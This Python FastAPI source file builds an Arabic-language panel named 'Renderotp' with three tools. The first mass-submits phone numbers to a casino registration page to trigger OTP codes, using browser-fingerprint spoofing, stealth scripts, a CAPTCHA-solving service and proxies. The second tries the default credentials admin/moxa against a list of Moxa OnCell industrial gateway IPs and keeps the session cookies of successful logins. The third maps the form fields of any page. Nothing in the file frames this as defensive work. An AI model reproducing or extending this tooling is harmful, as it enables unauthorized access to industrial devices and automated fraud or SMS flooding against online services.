import asyncio
import base64
import csv
import io
import json
import os
import tempfile
import uuid
from datetime import datetime
from urllib.parse import urlparse

from fastapi import FastAPI, UploadFile, File, Form, HTTPException
from fastapi.responses import HTMLResponse, StreamingResponse, FileResponse
from playwright.async_api import async_playwright

from stealth import get_fingerprint, STEALTH_JS
from captcha_solver import CaptchaSolver

app = FastAPI(title="Renderotp Panel")

TWOCAPTCHA_API_KEY = os.getenv("TWOCAPTCHA_API_KEY", "")
JOBS = {}
MOXA_JOBS = {}
MAX_PHONES = 500
SHOT_DIR = os.path.join(tempfile.gettempdir(), "renderotp_shots")
os.makedirs(SHOT_DIR, exist_ok=True)


INDEX_HTML = """<!DOCTYPE html>
<html dir="rtl" lang="ar">
<head>
<meta charset="utf-8">
<title>Renderotp Panel</title>
<style>
  body{font-family:system-ui,sans-serif;background:#0f172a;color:#e2e8f0;padding:24px;max-width:1100px;margin:auto}
  h1{color:#38bdf8}h2{color:#94a3b8;font-size:18px;margin-top:0}
  .card{background:#1e293b;border-radius:12px;padding:20px;margin-bottom:20px}
  .card-moxa{background:#1e293b;border:1px solid #8b5cf6;border-radius:12px;padding:20px;margin-bottom:20px}
  label{display:block;margin-top:12px;color:#94a3b8;font-size:14px}
  input,button{width:100%;padding:10px;border-radius:8px;border:none;font-size:14px;box-sizing:border-box}
  input{background:#0f172a;color:#e2e8f0;margin-top:4px;border:1px solid #334155}
  button{background:#38bdf8;color:#0f172a;font-weight:bold;cursor:pointer;margin-top:16px}
  button:hover{background:#0ea5e9}button:disabled{background:#475569;cursor:not-allowed}
  .btn-moxa{background:#8b5cf6;color:white}.btn-moxa:hover{background:#7c3aed}
  .row{display:flex;gap:12px}.row>div{flex:1}
  .status{padding:12px;background:#0f172a;border-radius:8px;margin-top:12px;font-family:monospace;font-size:13px}
  table{width:100%;border-collapse:collapse;margin-top:12px;font-size:12px}
  th,td{padding:6px;border-bottom:1px solid #334155;text-align:right;vertical-align:top}
  th{color:#38bdf8}
  .ok{color:#22c55e}.fail{color:#ef4444}.pend{color:#eab308}
  .progress{height:8px;background:#0f172a;border-radius:4px;overflow:hidden;margin-top:8px}
  .progress-bar{height:100%;background:#38bdf8;transition:width .3s}
  a{color:#38bdf8}
</style>
</head>
<body>
  <h1>🎯 Renderotp — لوحة التحكم</h1>

  <!-- قسم تسجيل المواقع -->
  <div class="card">
    <h2>⚙️ تسجيل المواقع (Playwright)</h2>
    <form id="form">
      <label>ملف الأرقام (txt):</label>
      <input type="file" id="phones_file" accept=".txt" required>
      <div class="row">
        <div><label>مقدمة الدولة:</label><input type="text" id="country_code" value="+970" required></div>
        <div><label>عدد الدورات:</label><input type="number" id="cycles" value="1" min="1" required></div>
        <div><label>فاصل (ث):</label><input type="number" id="delay" value="5" min="1" required></div>
      </div>
      <label>رابط الموقع (BASE_URL):</label>
      <input type="text" id="base_url" placeholder="https://real-site.com" required>
      <label>البروكسي (اختياري):</label>
      <input type="text" id="proxy_url" placeholder="http://user:pass@ip:port">
      <button type="submit" id="startBtn">🚀 بدء التسجيل</button>
    </form>
    <div class="status" id="status" style="display:none"></div>
    <div id="resultsContainer" style="display:none">
      <div class="progress"><div class="progress-bar" id="progressBar" style="width:0%"></div></div>
      <p id="progressText"></p>
      <table id="resultsTable">
        <thead><tr><th>#</th><th>رقم</th><th>حالة</th><th>سبب</th></tr></thead>
        <tbody></tbody>
      </table>
    </div>
  </div>

  <!-- قسم Moxa OnCell -->
  <div class="card-moxa">
    <h2>🔐 تسجيل Moxa OnCell (Playwright)</h2>
    <form id="moxaForm">
      <label>ملف الأهداف (IP:port أو IP فقط - سطر لكل هدف):</label>
      <input type="file" id="moxa_file" accept=".txt" required>
      <div class="row">
        <div><label>اسم المستخدم:</label><input type="text" id="moxa_user" value="admin" required></div>
        <div><label>كلمة المرور:</label><input type="password" id="moxa_pass" value="moxa" required></div>
      </div>
      <button type="submit" id="moxaBtn" class="btn-moxa">🔓 بدء الدخول</button>
    </form>
    <div class="status" id="moxaStatus" style="display:none"></div>
    <div id="moxaResultsContainer" style="display:none">
      <div class="progress"><div class="progress-bar" id="moxaProgressBar" style="width:0%;background:#8b5cf6"></div></div>
      <p id="moxaProgressText"></p>
      <table id="moxaResultsTable">
        <thead><tr><th>#</th><th>الهدف</th><th>حالة</th><th>ملاحظة</th></tr></thead>
        <tbody></tbody>
      </table>
    </div>
  </div>

  <!-- قسم الفحص -->
  <div class="card">
    <h2>🕵️ مفتش الصفحات</h2>
    <form action="/inspect" method="get" target="_blank">
      <label>رابط الفحص:</label>
      <input type="text" name="url" placeholder="example.com">
      <label>بروكسي (اختياري):</label>
      <input type="text" name="proxy" placeholder="http://user:pass@ip:port">
      <button type="submit">🔍 فحص</button>
    </form>
  </div>

<script>
// --- منطق التسجيل (Playwright) ---
const form=document.getElementById('form');
const statusEl=document.getElementById('status');
const resultsContainer=document.getElementById('resultsContainer');
let currentJob=null, pollTimer=null;

form.addEventListener('submit',async e=>{
  e.preventDefault();
  const btn=document.getElementById('startBtn');btn.disabled=true;
  statusEl.style.display='block';statusEl.textContent='📤 جاري الرفع...';
  const fd=new FormData();
  fd.append('file',document.getElementById('phones_file').files[0]);
  fd.append('country_code',document.getElementById('country_code').value);
  fd.append('cycles',document.getElementById('cycles').value);
  fd.append('delay',document.getElementById('delay').value);
  fd.append('base_url',document.getElementById('base_url').value);
  fd.append('proxy_url',document.getElementById('proxy_url').value);
  try{
    const r=await fetch('/start',{method:'POST',body:fd});
    const data=await r.json();
    if(!r.ok) throw new Error(data.detail||'خطأ');
    currentJob=data.job_id;
    statusEl.textContent=`✅ بدأت العملية (${data.total} محاولة)`;
    resultsContainer.style.display='block';
    startPolling();
  }catch(err){statusEl.textContent='❌ '+err.message;btn.disabled=false;}
});
function startPolling(){if(pollTimer)clearInterval(pollTimer);pollTimer=setInterval(fetchStatus,2000);}
async function fetchStatus(){
  if(!currentJob)return;
  try{
    const r=await fetch('/status/'+currentJob);
    const data=await r.json();
    const pct=data.total?Math.round(data.done/data.total*100):0;
    document.getElementById('progressBar').style.width=pct+'%';
    document.getElementById('progressText').textContent=`${data.done} / ${data.total} (${pct}%) — ${data.status}`;
    const tb=document.querySelector('#resultsTable tbody');tb.innerHTML='';
    data.results.slice().reverse().forEach((r,i)=>{
      const cls=r.status==='otp_pending'?'pend':r.status==='success'?'ok':'fail';
      tb.innerHTML+=`<tr><td>${data.results.length-i}</td><td>${r.phone}</td><td class="${cls}">${r.status}</td><td>${r.reason||''}</td></tr>`;
    });
    if(['completed','error','stopped'].includes(data.status)){clearInterval(pollTimer);document.getElementById('startBtn').disabled=false;}
  }catch(e){console.error(e);}
}

// --- منطق Moxa ---
const moxaForm=document.getElementById('moxaForm');
const moxaStatus=document.getElementById('moxaStatus');
const moxaResultsContainer=document.getElementById('moxaResultsContainer');
let currentMoxaJob=null, moxaPollTimer=null;

moxaForm.addEventListener('submit',async e=>{
  e.preventDefault();
  const btn=document.getElementById('moxaBtn');btn.disabled=true;
  moxaStatus.style.display='block';moxaStatus.textContent='📤 جاري رفع الملف...';
  const fd=new FormData();
  fd.append('file',document.getElementById('moxa_file').files[0]);
  fd.append('user',document.getElementById('moxa_user').value);
  fd.append('password',document.getElementById('moxa_pass').value);
  try{
    const r=await fetch('/start-moxa',{method:'POST',body:fd});
    const data=await r.json();
    if(!r.ok) throw new Error(data.detail||'خطأ');
    currentMoxaJob=data.job_id;
    moxaStatus.textContent=`✅ بدأ الفحص (${data.total} هدف)`;
    moxaResultsContainer.style.display='block';
    startMoxaPolling();
  }catch(err){moxaStatus.textContent='❌ '+err.message;btn.disabled=false;}
});

function startMoxaPolling(){if(moxaPollTimer)clearInterval(moxaPollTimer);moxaPollTimer=setInterval(fetchMoxaStatus,2000);}

async function fetchMoxaStatus(){
  if(!currentMoxaJob)return;
  try{
    const r=await fetch('/status-moxa/'+currentMoxaJob);
    const data=await r.json();
    const pct=data.total?Math.round(data.done/data.total*100):0;
    document.getElementById('moxaProgressBar').style.width=pct+'%';
    document.getElementById('moxaProgressText').textContent=`${data.done} / ${data.total} (${pct}%) — ${data.status}`;
    const tb=document.querySelector('#moxaResultsTable tbody');tb.innerHTML='';
    data.results.slice().reverse().forEach((res,i)=>{
      const cls=res.status==='success'?'ok':'fail';
      tb.innerHTML+=`<tr><td>${data.results.length-i}</td><td dir="ltr" style="text-align:left">${res.target}</td><td class="${cls}">${res.status}</td><td dir="ltr" style="text-align:left;font-size:10px">${res.reason||''}</td></tr>`;
    });
    if(['completed','error','stopped'].includes(data.status)){clearInterval(moxaPollTimer);document.getElementById('moxaBtn').disabled=false;}
  }catch(e){console.error(e);}
}
</script>
</body>
</html>
"""

@app.get("/", response_class=HTMLResponse)
async def index(): return INDEX_HTML

@app.get("/health")
async def health(): return {"status": "ok", "has_api_key": bool(TWOCAPTCHA_API_KEY)}

# ================= ROUTES MOXA =================
@app.post("/start-moxa")
async def start_moxa(
    file: UploadFile = File(...),
    user: str = Form(...),
    password: str = Form(...)
):
    raw = await file.read()
    text = raw.decode("utf-8", errors="ignore")
    targets = [ln.strip() for ln in text.splitlines() if ln.strip() and not ln.startswith("#")]
    
    if not targets: raise HTTPException(400, "الملف فارغ")

    job_id = str(uuid.uuid4())[:8]
    MOXA_JOBS[job_id] = {
        "status": "running", "total": len(targets), "done": 0, "results": []
    }
    asyncio.create_task(run_moxa_job(job_id, targets, user, password))
    return {"job_id": job_id, "total": len(targets)}

@app.get("/status-moxa/{job_id}")
async def status_moxa(job_id: str):
    if job_id not in MOXA_JOBS: raise HTTPException(404)
    return MOXA_JOBS[job_id]

async def run_moxa_job(job_id, targets, user, password):
    job = MOXA_JOBS[job_id]
    for target in targets:
        res = await moxa_login_async(target, user, password)
        job["results"].append(res)
        job["done"] += 1
    job["status"] = "completed"

# ================= MOXA LOGIC (Async Playwright) =================
async def moxa_login_async(target_str, user, pw, timeout=15000):
    res = {"target": target_str, "status": "failed", "reason": ""}
    
    # تحليل الهدف لدعم IP:port و http/https
    scheme = "http"
    host = target_str
    if target_str.startswith("https://"):
        scheme = "https"
        host = target_str.replace("https://", "").split("/")[0]
    elif target_str.startswith("http://"):
        host = target_str.replace("http://", "").split("/")[0]
        
    base = f"{scheme}://{host}"

    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(
                headless=True,
                args=["--no-sandbox", "--disable-dev-shm-usage"]
            )
            ctx = await browser.new_context(ignore_https_errors=True)
            page = await ctx.new_page()
            
            # 1. فتح صفحة تسجيل الدخول
            await page.goto(f"{base}/Login.asp", wait_until="networkidle", timeout=timeout)
            
            # 2. إدخال البيانات والضغط
            await page.fill('input[name="Username"]', user)
            await page.fill('input[name="Password"]', pw)
            await page.click('input[name="Submit"]')
            await page.wait_for_load_state("networkidle", timeout=timeout)
            
            # 3. التحقق من النجاح
            await page.goto(f"{base}/home.asp", wait_until="networkidle", timeout=timeout)
            content = await page.content()
            
            ok = "toplogo" in content and "InputPassword" not in content
            
            if ok:
                res["status"] = "success"
                res["reason"] = "Login Successful"
                # حفظ الكوكيز
                cookies = await ctx.cookies()
                res["cookies"] = json.dumps(cookies)
            else:
                res["reason"] = "Wrong credentials or blocked"
                
            await browser.close()
    except Exception as e:
        res["reason"] = str(e)[:100]
        
    return res

# ================= ROUTES PLAYWRIGHT (Existing) =================
def _parse_proxy(proxy_str):
    if not proxy_str: return None
    p = urlparse(proxy_str)
    server = f"{p.scheme}://{p.hostname}:{p.port}" if p.port else f"{p.scheme}://{p.hostname}"
    d = {"server": server}
    if p.username and p.password:
        d["username"], d["password"] = p.username, p.password
    return d

@app.get("/inspect", response_class=HTMLResponse)
async def inspect(url: str = "", proxy: str = ""):
    url = url.strip()
    if not url.startswith(("http://", "https://")):
        url = "https://" + url if not url.startswith("//") else "https:" + url
    
    async with async_playwright() as p:
        launch_args = {"headless": True, "args": ["--disable-blink-features=AutomationControlled", "--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu"]}
        ps = _parse_proxy(proxy)
        if ps: launch_args["proxy"] = ps
        
        browser = await p.chromium.launch(**launch_args)
        try:
            fp = get_fingerprint()
            ctx = await browser.new_context(user_agent=fp["user_agent"], viewport=fp["viewport"], locale=fp["locale"], timezone_id=fp["timezone"])
            await ctx.add_init_script(STEALTH_JS)
            page = await ctx.new_page()
            await page.goto(url, wait_until="domcontentloaded", timeout=45000)
            await page.wait_for_timeout(3000)
            info = await page.evaluate("""() => {
                const v = el => !!(el.offsetWidth || el.offsetHeight);
                return {title: document.title, url: location.href, inputs: [...document.querySelectorAll('input, button, select, textarea')].filter(v).map(el => ({tag: el.tagName.toLowerCase(), type: el.type||'', name: el.name||'', id: el.id||'', placeholder: el.placeholder||'', text: (el.innerText||'').trim().slice(0,80), aria: el.getAttribute('aria-label')||''}))};
            }""")
            shot = await page.screenshot()
            info["screenshot_b64"] = base64.b64encode(shot).decode()
            
            rows = "".join(f"<tr><td>{i+1}</td><td>{f['tag']}</td><td>{f['type']}</td><td>{f['name']}</td><td>{f['id']}</td><td>{f['placeholder']}</td><td>{f['text']}</td><td>{f['aria']}</td></tr>" for i, f in enumerate(info["inputs"]))
            return f"""<!DOCTYPE html><html dir="rtl"><head><meta charset="utf-8"><title>Inspect</title><style>body{{font-family:system-ui;background:#0f172a;color:#e2e8f0;padding:24px;max-width:1100px;margin:auto}}h1,h2{{color:#38bdf8}}table{{width:100%;border-collapse:collapse;font-size:12px;margin:12px 0}}th,td{{padding:6px;border-bottom:1px solid #334155;text-align:right}}th{{color:#38bdf8}}code{{background:#1e293b;padding:2px 6px;border-radius:4px}}</style></head><body><h1>🕵️ نتيجة الفحص</h1><p><b>URL:</b> <code>{info['url']}</code></p><p><b>Title:</b> <code>{info['title']}</code></p><img src="data:image/png;base64,{info['screenshot_b64']}" style="max-width:100%;border-radius:8px"><h2>🔍 الحقول والأزرار ({len(info['inputs'])})</h2><table><thead><tr><th>#</th><th>tag</th><th>type</th><th>name</th><th>id</th><th>placeholder</th><th>text</th><th>aria</th></tr></thead><tbody>{rows}</tbody></table><p><a href="/">← رجوع</a></p></body></html>"""
        finally:
            await browser.close()

@app.post("/start")
async def start(file: UploadFile = File(...), country_code: str = Form(...), cycles: int = Form(...), delay: int = Form(...), base_url: str = Form(...), proxy_url: str = Form(None)):
    raw = await file.read()
    phones = list(dict.fromkeys([ln.strip() for ln in raw.decode("utf-8", errors="ignore").splitlines() if ln.strip() and not ln.startswith("#")]))
    if not phones: raise HTTPException(400, "الملف فارغ")
    
    job_id = str(uuid.uuid4())[:8]
    JOBS[job_id] = {"status": "queued", "total": len(phones)*cycles, "done": 0, "results": []}
    asyncio.create_task(run_job(job_id, phones, country_code, cycles, delay, base_url, proxy_url))
    return {"job_id": job_id, "total": len(phones)*cycles}

@app.get("/status/{job_id}")
async def status(job_id: str):
    if job_id not in JOBS: raise HTTPException(404)
    return JOBS[job_id]

async def run_job(job_id, phones, country_code, cycles, delay, base_url, proxy_url):
    job = JOBS[job_id]; job["status"] = "running"
    solver = CaptchaSolver(TWOCAPTCHA_API_KEY)
    reg_url = f"{base_url.rstrip('/')}/en/registration?type=fast&bonus=CASINO&currency=ILS"
    
    async with async_playwright() as p:
        args = {"headless": True, "args": ["--no-sandbox", "--disable-dev-shm-usage"]}
        ps = _parse_proxy(proxy_url)
        if ps: args["proxy"] = ps
        browser = await p.chromium.launch(**args)
        
        try:
            for cycle in range(1, cycles + 1):
                for phone in phones:
                    if job["status"] == "stopped": return
                    res = await run_one(browser, solver, phone, country_code, reg_url, cycle, job_id)
                    job["results"].append(res); job["done"] += 1
                    await asyncio.sleep(delay)
        finally: await browser.close()
    job["status"] = "completed"

async def run_one(browser, solver, phone, country_code, reg_url, cycle, job_id):
    fp = get_fingerprint()
    ctx = await browser.new_context(user_agent=fp["user_agent"], viewport=fp["viewport"], locale=fp["locale"], timezone_id=fp["timezone"])
    res = {"phone": phone, "cycle": cycle, "status": "failed", "reason": ""}
    try:
        await ctx.add_init_script(STEALTH_JS)
        page = await ctx.new_page()
        await page.goto(reg_url, wait_until="domcontentloaded", timeout=45000)
        await page.wait_for_timeout(2500)
        
        # محاولة بسيطة للإدخال
        for sel in ['input[type="tel"]', 'input[name*="phone" i]']:
            el = await page.query_selector(sel)
            if el: await el.fill(f"{country_code}{phone}"); break
            
        try:
            await page.wait_for_selector('input[name*="code" i], input[type="number"]', timeout=15000)
            res["status"] = "otp_pending"
        except: res["reason"] = "no OTP field"
    except Exception as e: res["reason"] = str(e)[:100]
    finally: await ctx.close()
    return res

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=int(os.getenv("PORT", "8000")))
